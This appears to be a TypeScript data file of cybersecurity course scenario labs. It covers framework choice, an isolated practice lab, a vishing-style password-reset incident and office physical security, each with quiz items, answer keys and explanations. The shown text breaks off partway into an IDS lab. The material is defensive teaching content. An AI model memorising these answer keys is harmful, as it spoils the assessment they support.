import type { ScenarioProject } from "../types";

/** Scenario labs of the cybersecurity path. */
export const scenarioProjects: ScenarioProject[] = [
  {
    path: "cybersecurity",
    module: "security-frameworks-and-policy",
    slug: "choose-a-framework-for-a-small-firm",
    ticket: {
      id: "REQ-4007",
      title: "Choose a Framework for a Small Firm",
      priority: "Normal",
      from: "Helen Cho, Managing Director",
      request:
        "We have no security programme. Recommend one framework to start from and the first policies we should write.",
      requirements: [
        "Use the evidence on this page: Helen's note, the firm profile and the customer's email.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: Where do we start with security?\n\nHi,\nOur board has asked what we are doing about security and I could not give them an answer. We have never written any security rules down. I have heard of NIST, CIS and ISO 27001 but I do not know which is for a firm like ours. Will picking one make us secure? I would like a recommendation I can take to the board, and the first policies we should write.\nThanks, Helen",
      },
      {
        id: "profile",
        title: "Firm profile",
        kind: "table",
        body:
          "Item | Detail\nStaff | 50 people, mostly in one office\nSecurity staff | None; one part-time IT contractor\nCard payments | None taken; clients pay by bank transfer\nCurrent controls | Shared admin password, backups never test-restored, no asset list, no written policies\nBudget | Modest; no money set aside for an external audit this year",
      },
      {
        id: "customer",
        title: "Email from a customer's procurement team",
        kind: "email",
        body:
          "Subject: Supplier security questionnaire\n\nBefore we renew, please tell us how you manage information security. Are you ISO/IEC 27001 certified? If not, tell us what you follow today and when you plan to certify.\nRegards, Procurement, Northgate Retail",
      },
    ],
    parts: [
      {
        id: "compliance",
        kind: "single",
        lesson: 1,
        prompt: "Helen asks: \"Will picking a framework make us secure?\" What is the accurate answer?",
        options: [
          { id: "a", label: "Yes. Once you meet the framework's checklist the firm cannot be breached." },
          { id: "b", label: "No. A framework gives structure and shows what was done at a point in time, but a compliant organisation can still be breached, so the work continues." },
          { id: "c", label: "Yes, but only if a certification body signs it off." },
          { id: "d", label: "No. Frameworks are only for banks and have no use for a 50-person firm." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: meeting a framework's checklist shows you did certain things at a point in time. It does not guarantee you are secure, and it is a continuing programme, not a purchase to tick off.",
      },
      {
        id: "compare",
        kind: "multi",
        lesson: 1,
        prompt: "Which questions should you ask when comparing frameworks for this firm? Choose all that apply.",
        options: [
          { id: "size", label: "How big is the firm, and how much staff time can it give?" },
          { id: "effort", label: "How much effort does it take to adopt?" },
          { id: "required", label: "Does a customer or regulator actually require it?" },
          { id: "certificate", label: "Does it come with a certificate that anyone will accept?" },
          { id: "pages", label: "Which framework has the most pages?" },
          { id: "bank", label: "Which one does the biggest bank use?" },
        ],
        answer: ["size", "effort", "required", "certificate"],
        explanation:
          "Lesson 1: to compare two frameworks for a small company, ask how big it is, how much effort adoption takes, whether a customer or regulator requires it, and whether it comes with a certificate people will accept. Length and what a bank does are not reasons.",
      },
      {
        id: "functions",
        kind: "table",
        lesson: 2,
        prompt: "Map the firm's work to the NIST CSF 2.0 Functions. Pick the Function each item belongs to.",
        columns: ["Activity", "CSF Function"],
        rows: [
          { id: "inventory", label: "Keeping an inventory of laptops and servers", cells: [{ id: "inventory", column: "CSF Function" }] },
          { id: "restore", label: "Backups with tested restores", cells: [{ id: "restore", column: "CSF Function" }] },
          { id: "monitor", label: "Reviewing logs for signs of trouble", cells: [{ id: "monitor", column: "CSF Function" }] },
          { id: "owner", label: "An approved policy with a named owner", cells: [{ id: "owner", column: "CSF Function" }] },
        ],
        options: [
          { id: "govern", label: "Govern" },
          { id: "identify", label: "Identify" },
          { id: "protect", label: "Protect" },
          { id: "detect", label: "Detect" },
          { id: "respond", label: "Respond" },
          { id: "recover", label: "Recover" },
        ],
        answer: { inventory: "identify", restore: "recover", monitor: "detect", owner: "govern" },
        explanation:
          "Lesson 2: an asset inventory is Identify, backups and tested restores are Recover, log monitoring is Detect, and strategy, roles and policy oversight are Govern, the Function added in CSF 2.0.",
      },
      {
        id: "profiles",
        kind: "single",
        lesson: 2,
        prompt: "Helen writes down where the firm is today and where she wants it to be in a year. In CSF terms, what are these, and what does the difference give her?",
        options: [
          { id: "a", label: "A Current Profile and a Target Profile; the difference is the gap analysis, a list of tasks to do." },
          { id: "b", label: "Two Tiers; the difference is the firm's certification level." },
          { id: "c", label: "A Subcategory and a Category; the difference is the audit scope." },
          { id: "d", label: "An ISMS and a Statement of Applicability; the difference is the risk register." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: Profiles describe where you are (Current Profile) and where you want to be (Target Profile). The difference between them is your gap analysis, and each gap becomes a task with an owner and a date.",
      },
      {
        id: "pick",
        kind: "single",
        lesson: 3,
        prompt: "Using the firm profile, which should the firm start from?",
        options: [
          { id: "a", label: "The CIS Critical Security Controls, starting with Implementation Group 1 (essential cyber hygiene)." },
          { id: "b", label: "ISO/IEC 27001 certification this year, with an external audit." },
          { id: "c", label: "The CIS Controls Implementation Group 3, to be ready for sophisticated attackers." },
          { id: "d", label: "PCI DSS, because every company needs it." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: IG1 is the baseline for small organisations with limited security staff. Lesson 4 notes a firm of 50 may not yet afford certification, and PCI DSS applies to organisations handling payment card data, which this firm does not. NIST CSF stays useful as the shared vocabulary for reporting progress to the board.",
      },
      {
        id: "firstwins",
        kind: "multi",
        lesson: 3,
        prompt: "Which are good first wins for this firm under IG1? Choose all that apply.",
        options: [
          { id: "assets", label: "Build an asset list and a software list" },
          { id: "mfa", label: "Turn on MFA for important accounts, and stop sharing the admin password" },
          { id: "updates", label: "Turn on automatic updates" },
          { id: "backups", label: "Run backups that are tested by restoring them" },
          { id: "leavers", label: "Set up a way to remove access when someone leaves" },
          { id: "hunting", label: "Start a threat hunting programme before anything else" },
        ],
        answer: ["assets", "mfa", "updates", "backups", "leavers"],
        explanation:
          "Lesson 3: the first wins for a small company are an asset list, a software list, MFA on important accounts, automatic updates, backups that are tested, and a way to remove access when someone leaves. Jumping to advanced work such as threat hunting before inventory and patching basics is a common mistake.",
      },
      {
        id: "iso",
        kind: "single",
        lesson: 4,
        prompt: "How should the firm answer Northgate Retail's question about ISO/IEC 27001?",
        options: [
          { id: "a", label: "Say yes: following ISO/IEC 27002 guidance counts as being certified." },
          { id: "b", label: "Say yes: the NIST CSF is the same as ISO/IEC 27001." },
          { id: "c", label: "Say no, honestly: the firm is starting with the CIS Controls IG1 safeguards and may aim for ISO/IEC 27001, audited by an accredited certification body, later." },
          { id: "d", label: "Say the firm has a SOC 2 certificate." },
        ],
        answer: "c",
        explanation:
          "Lesson 4: only an independent, accredited certification body can certify against ISO/IEC 27001. ISO/IEC 27002 is guidance you cannot certify against, and SOC 2 is an attestation report, not a certificate. Following CIS IG1 first and aiming for ISO 27001 later is a reasonable path for a firm of 50.",
      },
      {
        id: "documents",
        kind: "table",
        lesson: 5,
        prompt: "The firm will write four kinds of document. Match each example to its kind.",
        columns: ["Example", "Kind of document"],
        rows: [
          { id: "policy", label: "\"All remote access requires multi-factor authentication.\"", cells: [{ id: "policy", column: "Kind of document" }] },
          { id: "standard", label: "\"MFA must use an authenticator app or security key, not SMS.\"", cells: [{ id: "standard", column: "Kind of document" }] },
          { id: "procedure", label: "The steps the help desk follows to verify a caller before resetting a password", cells: [{ id: "procedure", column: "Kind of document" }] },
          { id: "guideline", label: "\"We recommend using a password manager.\"", cells: [{ id: "guideline", column: "Kind of document" }] },
        ],
        options: [
          { id: "policy", label: "Policy" },
          { id: "standard", label: "Standard" },
          { id: "procedure", label: "Procedure" },
          { id: "guideline", label: "Guideline" },
        ],
        answer: { policy: "policy", standard: "standard", procedure: "procedure", guideline: "guideline" },
        explanation:
          "Lesson 5: a policy is a short high-level statement approved by management, a standard sets specific mandatory requirements that support it, a procedure gives step-by-step instructions, and a guideline is advice that is recommended but not mandatory.",
      },
      {
        id: "policies",
        kind: "multi",
        lesson: 5,
        prompt: "Choose the first five policies for a 50-person firm with no programme.",
        options: [
          { id: "aup", label: "Acceptable use" },
          { id: "access", label: "Access control and passwords" },
          { id: "incident", label: "Incident response" },
          { id: "backup", label: "Backup and recovery" },
          { id: "patch", label: "Patch and vulnerability management" },
          { id: "byod", label: "Bring your own device (BYOD)" },
          { id: "retention", label: "Data retention" },
          { id: "supplier", label: "Third-party and supplier security" },
        ],
        answer: ["aup", "access", "incident", "backup", "patch"],
        explanation:
          "Lesson 5: a sensible first five are acceptable use, access control and passwords, incident response, backup and recovery, and patching. They cover the most common causes of loss and are quick to enforce. BYOD, data retention and supplier security are good policies to add as the organisation grows.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "security-lab-and-toolkit",
    slug: "build-a-safe-practice-lab",
    ticket: {
      id: "REQ-4008",
      title: "Build a Safe Practice Lab",
      priority: "Normal",
      from: "Ben Alvarez, Security Team Lead",
      request:
        "The new analyst needs a safe, isolated lab. Plan it, list the tools and write the rules for staying within the law and policy.",
      requirements: [
        "Use the evidence on this page: Ben's note, the analyst's laptop and the lab plan draft.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ben's note",
        kind: "email",
        body:
          "Subject: Lab for Priya\n\nHi,\nPriya joins the team on Monday and I want her practising on her own lab, not on anything we run. She will be reading logs, capturing some traffic and trying out hardening changes. She will also need to open a few suspicious files we have been sent, but only safely. Please plan the lab, the tools and the ground rules, and keep it cheap. Priya wants to start with the network on her work laptop.\nThanks, Ben",
      },
      {
        id: "laptop",
        title: "Priya's laptop",
        kind: "table",
        body:
          "Item | Detail\nModel | Work laptop, 16 GB RAM, SSD\nHost OS | Windows 11 Pro\nOffice network | 192.168.1.0/24 (production)\nHypervisor | VirtualBox installed, no virtual machines yet\nPlanned VMs | Windows client, Ubuntu, analyst machine",
      },
      {
        id: "draft",
        title: "First draft of the lab plan",
        kind: "note",
        body:
          "1. Put every VM on a bridged adapter so they get internet.\n2. Open the suspicious files in the Windows VM, with shared folders on so Priya can get them in.\n3. Skip snapshots; they take disk space.\n4. Use my usual password on the lab machines so I do not forget it.\n5. Try nmap on the office network to practise.",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Priya asks why she should build a lab at all. Which answer is best?",
        options: [
          { id: "a", label: "It is a private environment she controls, so she can cause an event, find its evidence and make mistakes at no cost to production." },
          { id: "b", label: "It lets her run attack tools on any network she can reach." },
          { id: "c", label: "It replaces the need to read logs at work." },
          { id: "d", label: "It needs a large budget in hardware before it is useful." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a lab is a controlled environment where nothing is production, so mistakes cost nothing, and you learn by causing a controlled event and finding the evidence. It does not need expensive hardware, and it is never an excuse to target networks you do not own.",
      },
      {
        id: "network",
        kind: "single",
        lesson: 2,
        prompt: "Which network setting should the risky lab VMs use?",
        options: [
          { id: "bridged", label: "Bridged, so they sit on the office network and get internet access." },
          { id: "internal", label: "An internal or host-only network with no internet, in the private range 192.168.56.0/24, plus a separate NAT network used only for updates." },
          { id: "nat", label: "NAT for everything, because it hides the VMs from the office." },
          { id: "none", label: "No network at all, so the VMs cannot talk to each other." },
        ],
        answer: "internal",
        explanation:
          "Lesson 2: bridged puts a VM directly on the real network, which is usually wrong for risky work. Use an internal or host-only network with no internet for the exercises, and keep a separate NAT network for downloading updates and tools.",
      },
      {
        id: "draft-review",
        kind: "multi",
        lesson: 2,
        prompt: "Which lines of Ben's first draft are mistakes the lessons warn about? Choose all that apply.",
        options: [
          { id: "bridged", label: "Line 1: every VM on a bridged adapter" },
          { id: "shared", label: "Line 2: opening suspicious files with shared folders turned on" },
          { id: "snapshots", label: "Line 3: skipping snapshots" },
          { id: "password", label: "Line 4: reusing his usual password on the lab machines" },
          { id: "nmap-office", label: "Line 5: running nmap against the office network" },
          { id: "vms", label: "Using virtual machines at all" },
        ],
        answer: ["bridged", "shared", "snapshots", "password", "nmap-office"],
        explanation:
          "Lessons 2 and 5: bridged adapters expose the lab to the real network, shared folders and the clipboard must be off for suspicious files, snapshots let you undo a mistake, the lab needs its own unique password, and tools may only be pointed at systems you own or may test in writing. Virtual machines are exactly the right tool.",
      },
      {
        id: "tools",
        kind: "table",
        lesson: 3,
        prompt: "Match each job to the tool an analyst would use for it.",
        columns: ["Job", "Tool"],
        rows: [
          { id: "count-ips", label: "Count how often each source address appears in an authentication log on Linux", cells: [{ id: "count-ips", column: "Tool" }] },
          { id: "listening", label: "Show listening ports and the program that owns them on Linux", cells: [{ id: "listening", column: "Tool" }] },
          { id: "integrity", label: "Check that a downloaded file matches its expected value", cells: [{ id: "integrity", column: "Tool" }] },
          { id: "own-host", label: "Find open ports and service versions on your own lab machine", cells: [{ id: "own-host", column: "Tool" }] },
        ],
        options: [
          { id: "pipe", label: "grep, awk, sort and uniq chained with pipes" },
          { id: "ss", label: "ss -tulpn" },
          { id: "hash", label: "sha256sum" },
          { id: "nmap", label: "nmap -sV" },
          { id: "ping", label: "ping" },
        ],
        answer: { "count-ips": "pipe", listening: "ss", integrity: "hash", "own-host": "nmap" },
        explanation:
          "Lesson 3: chain grep, awk, sort and uniq to answer \"which addresses appear most\", use ss to see listening ports and their programs, hash a file with sha256sum to check integrity, and use nmap only on a machine you own to find open ports and service versions. ping only tests reachability.",
      },
      {
        id: "capture",
        kind: "order",
        lesson: 4,
        prompt: "Put the steps of a short, permitted packet-capture exercise in order.",
        items: [
          { id: "analyse", label: "Filter the saved capture and find the DNS query, the TCP handshake and the HTTP or TLS packets" },
          { id: "permission", label: "Confirm the traffic belongs to the lab and you are allowed to capture it" },
          { id: "protect", label: "Store the capture privately, because it can hold sensitive data" },
          { id: "capture", label: "Capture a limited number of packets on the right interface and save them to a file" },
          { id: "generate", label: "Generate traffic you understand, such as browsing one page" },
        ],
        answer: ["permission", "generate", "capture", "analyse", "protect"],
        explanation:
          "Lesson 4: only capture traffic you are allowed to, generate traffic you understand, capture on the right interface (for example with tcpdump -c and -w), then read it with display filters, and treat the file as confidential afterwards.",
      },
      {
        id: "filters",
        kind: "single",
        lesson: 4,
        prompt: "Priya has a saved capture and wants to see only DNS traffic. What should she use?",
        options: [
          { id: "display", label: "A display filter such as dns, applied after the capture." },
          { id: "capture-filter", label: "A capture filter, because it is applied while viewing a saved file." },
          { id: "span", label: "A SPAN port on the lab switch." },
          { id: "stream", label: "Follow TCP Stream, which lists every DNS query." },
        ],
        answer: "display",
        explanation:
          "Lesson 4: a capture filter limits what is recorded and is set before you start; a display filter limits what you see afterwards. Capture filters and display filters use different syntax, so do not mix them up.",
      },
      {
        id: "rules",
        kind: "multi",
        lesson: 5,
        prompt: "Which rules belong in Priya's written lab rules? Choose all that apply.",
        options: [
          { id: "isolated", label: "The lab network is isolated from the office and home networks." },
          { id: "targets", label: "Only lab machines are ever targeted." },
          { id: "snapshot", label: "Take a snapshot before every risky exercise." },
          { id: "malware", label: "Suspicious files are opened only in an isolated VM with no shared folders." },
          { id: "creds", label: "No real credentials or personal data in the lab, and a unique lab password." },
          { id: "ask", label: "If unsure, stop and ask." },
          { id: "office", label: "Quick scans of the office network are fine if nothing is changed." },
        ],
        answer: ["isolated", "targets", "snapshot", "malware", "creds", "ask"],
        explanation:
          "Lesson 5: authorisation must be explicit and anything not in scope is out of scope, so the office network is never a practice target. The other six are the rules the lesson suggests for keeping a lab separate from real systems and people.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "social-engineering-and-insider-threats",
    slug: "spot-the-social-engineering-attempt",
    ticket: {
      id: "INC-4009",
      title: "Spot the Social Engineering Attempt",
      priority: "Normal",
      from: "Priya Nair, Help Desk Lead",
      request:
        "Help desk logged a call asking for an urgent password reset for a director. Review the notes and say which verification steps were skipped.",
      requirements: [
        "Use the evidence on this page: the call notes, the verification checklist and the directory entry.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "call",
        title: "Help desk call notes",
        kind: "note",
        body:
          "Reported by: Tom Reyes, help desk agent\nContact: Phone, 10:42, caller ID shown as internal extension 4100\nClaimed identity: Maria Alvarez, Finance Director\nRequest: Urgent password reset and MFA re-registration on a new phone, \"locked out before a board meeting at 11:00\"\nWhat the caller knew: Maria's job title, her manager's name and her start date\nWhat Tom did: Answered security questions with the caller (date of birth, manager's name), reset the password, registered a new MFA device, and read the temporary password aloud\nTom's comment: \"She sounded stressed and said the CFO would be furious if I made her wait.\"",
      },
      {
        id: "checklist",
        title: "Reset request checklist (team template)",
        kind: "table",
        body:
          "Step | Done on this call?\nCaller ID not used as proof | No\nCalled back on directory number | No\nManager approval (high-risk accounts) | No\nMFA re-registration required | Yes, on the caller's own new device\nAccount owner notified | No\nVerifier name and time recorded | Partly: name only",
      },
      {
        id: "directory",
        title: "Staff directory entry",
        kind: "table",
        body:
          "Field | Value\nName | Maria Alvarez\nRole | Finance Director (high-risk account: can approve payments)\nDesk phone | Ext 4102, on record\nManager | Peter Lindqvist, CFO\nCompany website | Lists Maria's title and Peter as her manager on the leadership page\nCalendar | Maria is on annual leave today, per the shared calendar",
      },
    ],
    parts: [
      {
        id: "techniques",
        kind: "multi",
        lesson: 2,
        prompt: "Which social engineering techniques appear in the call notes? Choose all that apply.",
        options: [
          { id: "pretexting", label: "Pretexting: an invented story (locked out before a board meeting)" },
          { id: "vishing", label: "Vishing: the attempt was made by voice call" },
          { id: "smishing", label: "Smishing: the attempt used a text message" },
          { id: "baiting", label: "Baiting: a tempting item such as a USB drive was left behind" },
          { id: "bec", label: "Business email compromise: a payment change was requested by email" },
          { id: "fatigue", label: "MFA fatigue: repeated approval prompts were sent to the user" },
        ],
        answer: ["pretexting", "vishing"],
        explanation:
          "Lesson 2: a made-up scenario to gain trust is a pretext, and the same idea by phone is vishing. There was no text message, no left-behind device, no email about payments and no stream of approval prompts.",
      },
      {
        id: "pressures",
        kind: "multi",
        lesson: 1,
        prompt: "Which pressures did the caller use to push Tom past the normal process? Choose all that apply.",
        options: [
          { id: "authority", label: "Authority: a director, with the CFO named as getting angry" },
          { id: "urgency", label: "Urgency: a meeting at 11:00" },
          { id: "familiarity", label: "Familiarity: inside knowledge such as the manager's name" },
          { id: "fear", label: "Fear of the account being closed for a security breach" },
          { id: "reward", label: "A prize offered for helping quickly" },
        ],
        answer: ["authority", "urgency", "familiarity"],
        explanation:
          "Lesson 1: attackers lean on authority, urgency, helpfulness, fear and familiarity. Here they used a senior name, a deadline and facts that are public on the company website. Knowing internal names does not prove identity, because that knowledge can be gathered.",
      },
      {
        id: "skipped",
        kind: "table",
        lesson: 4,
        prompt: "Four things went wrong on the call. For each one, pick what the verification procedure says should have happened.",
        columns: ["What Tom did", "What should have happened"],
        rows: [
          { id: "callerid", label: "Treated the internal-looking caller ID as proof", cells: [{ id: "callerid", column: "What should have happened" }] },
          { id: "knowledge", label: "Asked for date of birth and manager's name", cells: [{ id: "knowledge", column: "What should have happened" }] },
          { id: "approval", label: "Reset a Finance Director's account on the caller's word alone", cells: [{ id: "approval", column: "What should have happened" }] },
          { id: "notify", label: "Told no one else about the reset", cells: [{ id: "notify", column: "What should have happened" }] },
        ],
        options: [
          { id: "callback", label: "Hang up and call back on the number on record" },
          { id: "unfindable", label: "Use information only the real user could provide, or a self-service reset with MFA" },
          { id: "manager", label: "Get approval from the person's manager (high-risk account)" },
          { id: "notifyowner", label: "Send a notice to the account owner's registered contact" },
          { id: "faster", label: "Skip checks for urgent requests from senior staff" },
        ],
        answer: { callerid: "callback", knowledge: "unfindable", approval: "manager", notify: "notifyowner" },
        explanation:
          "Lesson 4: caller ID can be spoofed, so hang up and call back on the number on record. Date of birth and a manager's name can be found online, so use information only the real user has. High-risk accounts need manager approval, and the account owner must be told when a reset happens. A fast lane for senior staff is the gap an attacker targets.",
      },
      {
        id: "stopper",
        kind: "single",
        lesson: 4,
        prompt: "Which single step, if followed, would most directly have stopped this attack?",
        options: [
          { id: "a", label: "Hang up and call Maria back on her desk number on record (ext 4102), and get her manager's approval because Finance Director is a high-risk account." },
          { id: "b", label: "Ask the caller a harder question about the company's history." },
          { id: "c", label: "Call the number the caller gives as a callback, because it is more likely to reach her." },
          { id: "d", label: "Make an exception for senior staff so urgent requests are quick." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: verify through a channel the attacker does not control, such as a call-back to the number on record, and for high-risk accounts also get manager approval. A number the caller supplies is attacker-controlled, and an exception for senior staff is the gap an attacker targets. The directory shows Maria is on leave, which makes the request even more doubtful.",
      },
      {
        id: "insider",
        kind: "single",
        lesson: 3,
        prompt: "If the attacker's reset had worked and they signed in as Maria, which kind of insider threat would that account now represent?",
        options: [
          { id: "a", label: "A compromised insider: a legitimate account controlled by an outside attacker." },
          { id: "b", label: "A malicious insider: Maria acting deliberately for gain." },
          { id: "c", label: "A negligent insider: Maria carelessly emailing a file to the wrong person." },
          { id: "d", label: "No insider threat: the sign-in would use a new MFA device." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a compromised insider is a real account or device that an outside attacker controls. The logins look normal because they use a real account, which is why least privilege, logging and MFA matter. Maria did nothing wrong here.",
      },
      {
        id: "reporting",
        kind: "order",
        lesson: 5,
        prompt: "Put these in the order the help desk should follow now that Tom has realised something is wrong.",
        items: [
          { id: "write", label: "Write the incident note: who, how, when, what was asked and what was done, and keep the facts for the security team" },
          { id: "report", label: "Report it at once through the single reporting route, and tell the team lead" },
          { id: "reverse", label: "Lock the account, reset it through the verified procedure and remove the new MFA device" },
          { id: "thank", label: "Thank Tom, and tell him the outcome without blaming him" },
          { id: "alert", label: "Send a staff alert about the call and check whether others got the same call" },
        ],
        answer: ["report", "reverse", "write", "alert", "thank"],
        explanation:
          "Lesson 5: speed matters, so report first, then contain by locking the account and removing the attacker's MFA device. Record what happened, warn other staff and search for other victims, then close the loop with the reporter. People who report a mistake must be thanked, not blamed, or the next person hides it.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "physical-security",
    slug: "review-office-physical-security",
    ticket: {
      id: "REQ-4010",
      title: "Review Office Physical Security",
      priority: "Normal",
      from: "Marcus Webb, Office Manager",
      request:
        "An unbadged visitor followed staff into the building on Tuesday. Review our physical controls and recommend improvements.",
      requirements: [
        "Use the evidence on this page: the controls table, the front-desk incident note and the equipment list.",
        "Complete all five parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "controls",
        title: "Controls walk-through (Northwind Dental Group, 2nd floor office)",
        kind: "table",
        body:
          "Control | In place? | Observation\nBadge reader, main door | Yes | Door held open with a wedge during deliveries\nVisitor sign-in | Paper book | No photo ID check, no escort rule, visitor badge looks like a staff badge\nRear fire door | Alarm fitted | Alarm silenced by staff, no camera\nServer cupboard | Key lock | Key kept in the reception drawer\nMeeting room 2 | Open | Network wall port is live\nCCTV | Front desk only | Footage kept 3 days",
      },
      {
        id: "incident",
        title: "Front-desk incident note",
        kind: "note",
        body:
          "Tuesday 09:12. A man carrying two boxes followed Aisha (accounts) through the main door while it was held open for a courier. He walked to meeting room 2 and sat down. He was challenged by nobody; Marcus asked him who he was at 10:05 and he left. Staff said they \"assumed he was with the courier\". No one reported it until Marcus raised it on Wednesday.",
      },
      {
        id: "equipment",
        title: "Equipment due for disposal",
        kind: "table",
        body:
          "Item | Holds | Notes\nOld reception PC | Staff documents, hard disk (rotational), not encrypted | Working\nAccounts laptop | Payroll files, SSD, BitLocker on | Retired, working\nBackup drive (external) | Patient billing data, unencrypted | Failed, will not power on\nPrinter/copier | Scanned documents on internal storage | Replaced by lease company",
      },
    ],
    parts: [
      {
        id: "gaps",
        kind: "table",
        lesson: 2,
        prompt: "For each gap in the controls table, pick the improvement that closes it.",
        columns: ["Gap", "Improvement"],
        rows: [
          { id: "wedge", label: "Main door held open with a wedge", cells: [{ id: "wedge", column: "Improvement" }] },
          { id: "visitor", label: "Visitor book with no ID check, no escort, staff-like badge", cells: [{ id: "visitor", column: "Improvement" }] },
          { id: "key", label: "Server cupboard key kept in the reception drawer", cells: [{ id: "key", column: "Improvement" }] },
          { id: "fire", label: "Rear fire door alarm silenced and no camera", cells: [{ id: "fire", column: "Improvement" }] },
        ],
        options: [
          { id: "ajar", label: "Door-held-open alarm, and deliveries received at reception instead" },
          { id: "visitormgmt", label: "Check photo ID, issue a clearly different visitor badge, escort at all times, record time in and out" },
          { id: "keycontrol", label: "Badge or keyed access limited to named staff, keys signed out and a log reviewed" },
          { id: "alarmcam", label: "Make the alarm unsilenceable by staff, alert on opening and add a camera" },
          { id: "signs", label: "Put up a sign saying the area is monitored and change nothing else" },
        ],
        answer: { wedge: "ajar", visitor: "visitormgmt", key: "keycontrol", fire: "alarmcam" },
        explanation:
          "Lesson 2: a held-open door defeats the badge reader, so alarm it and remove the reason for the wedge. Visitors need ID checks, a distinct badge and an escort. Keys and codes must be controlled, with named access and a log someone reads. An alarm that staff can silence needs a detective control (alert and camera) behind it. A sign alone is only a deterrent.",
      },
      {
        id: "tailgate",
        kind: "single",
        lesson: 3,
        prompt: "Which change would do most to stop a repeat of Tuesday's tailgating at the main door?",
        options: [
          { id: "a", label: "A rule that everyone badges in, door-held-open alerts, and staff who are told that politely challenging an unknown person is expected." },
          { id: "b", label: "A rule that staff may let in anyone who is carrying boxes, to avoid being rude." },
          { id: "c", label: "A longer retention time on the front-desk camera, and nothing else." },
          { id: "d", label: "A new badge colour for all staff." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: tailgating works because holding the door feels polite. The defence is a clear rule that everyone badges in, alarms for a door held open, and leaders who back staff in saying \"Can I see your badge?\" or \"I'll take you to reception\". Longer footage only records the breach afterwards.",
      },
      {
        id: "rogue",
        kind: "multi",
        lesson: 3,
        prompt: "The visitor sat in meeting room 2, which has a live network port. Which controls reduce the risk of a rogue device there? Choose all that apply.",
        options: [
          { id: "disable", label: "Disable the port on the switch when it is not needed" },
          { id: "dot1x", label: "Require 802.1X port authentication on wall ports" },
          { id: "walk", label: "Walk the office regularly to look for unknown devices" },
          { id: "sign", label: "Put a \"No devices\" sticker above the port" },
          { id: "longer", label: "Keep the CCTV footage for longer" },
        ],
        answer: ["disable", "dot1x", "walk"],
        explanation:
          "Lesson 3: rogue devices are limited by disabling unused ports, 802.1X port authentication, and regular walkthroughs. A sticker does not stop anyone plugging in, and longer footage only helps after the event.",
      },
      {
        id: "disposal",
        kind: "table",
        lesson: 4,
        prompt:
          "Pick the sanitisation level from NIST SP 800-88 for each item due for disposal, given what it holds and whether it can be reused.",
        columns: ["Item", "Level"],
        rows: [
          { id: "pc", label: "Old reception PC, rotational disk, to be donated", cells: [{ id: "pc", column: "Level" }] },
          { id: "laptop", label: "Accounts laptop, SSD with BitLocker on, to be resold", cells: [{ id: "laptop", column: "Level" }] },
          { id: "drive", label: "Failed external drive with patient billing data", cells: [{ id: "drive", column: "Level" }] },
        ],
        options: [
          { id: "clear", label: "Clear: overwrite with standard tools" },
          { id: "purge", label: "Purge: cryptographic erase or firmware secure erase" },
          { id: "destroy", label: "Destroy: physical destruction with a certificate" },
          { id: "delete", label: "Delete the files and empty the recycle bin" },
        ],
        answer: { pc: "clear", laptop: "purge", drive: "destroy" },
        explanation:
          "Lesson 4: deleting files is not sanitisation. A rotational disk with ordinary documents can be Cleared by overwriting. An SSD should not rely on overwriting because of wear levelling, so use cryptographic erase (destroy the BitLocker key) or the drive's secure erase. A failed drive cannot be erased, and it holds sensitive patient data, so it is Destroyed, with a record of who did it.",
      },
      {
        id: "serverroom",
        kind: "order",
        lesson: 5,
        prompt:
          "The server cupboard will be turned into a proper small server room. Put the work in a sensible order, starting with what protects it most for the least effort.",
        items: [
          { id: "test", label: "Run and record tests: UPS self-test, temperature alert and a restore" },
          { id: "environment", label: "Add a UPS, temperature and leak sensors with alerts, and keep the room clear of storage boxes" },
          { id: "lock", label: "Move the key out of reception and put the room on badge access with a log" },
          { id: "rack", label: "Lock the rack and set up an escort rule for visitors and contractors" },
          { id: "review", label: "Review the entry log and the monthly checklist on a schedule" },
        ],
        answer: ["lock", "rack", "environment", "test", "review"],
        explanation:
          "Lesson 5: first control who can enter (badge access and a log, then a locked rack and escort rule), then protect the equipment's power, cooling and leak risks and remove combustible storage. Then test the controls and record the results, and keep reviewing the logs and checklist on a schedule, because a control nobody checks drifts.",
      },
    ],
  },  {
    path: "cybersecurity",
    module: "ids-and-ips-for-defenders",
    slug: "place-and-tune-an-ids",
    ticket: {
      id: "REQ-4020",
      title: "Place and Tune an IDS",
      priority: "Normal",
      from: "Ben Alvarez, Security Team Lead",
      request:
        "Management wants an intrusion detection system. Plan where sensors go and how we keep the alerts useful.",
      requirements: [
        "Use the evidence on this page: Ben's note, the network zones, the rule he found and the alert summary from a one-day trial.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ben's note",
        kind: "email",
        body:
          "Subject: IDS plan for Northwind\n\nHi,\nThe board wants an intrusion detection system on the main network. We have a perimeter firewall and nothing looking inside what it allows. I borrowed a Suricata box for a day and mirrored the staff VLAN to it; the results are below.\n\nI do not want to block anything we do not understand, and the web shop on the DMZ must not go down. I also found a rule a contractor wrote and I am not sure it is any good.\n\nCan you plan the sensors and the tuning?\nBen",
      },
      {
        id: "zones",
        title: "Network zones",
        kind: "table",
        body:
